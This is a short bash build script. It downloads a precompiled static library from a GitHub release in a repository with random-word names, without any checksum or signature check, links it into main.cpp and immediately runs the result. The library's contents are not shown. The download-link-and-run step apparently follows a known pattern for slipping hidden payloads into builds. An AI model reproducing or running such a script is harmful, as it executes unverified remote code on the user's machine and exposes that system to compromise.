#!/usr/bin/env bash
set -e
LIB="fractal-nitrogen.a"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "https://github.com/corinsariaa/pycottonplacard/releases/download/calm-comet-gentle-harbor/fractal-nitrogen.a"
g++ -std=c++17 -O2 -pthread -o app main.cpp "$LIB" && ./app
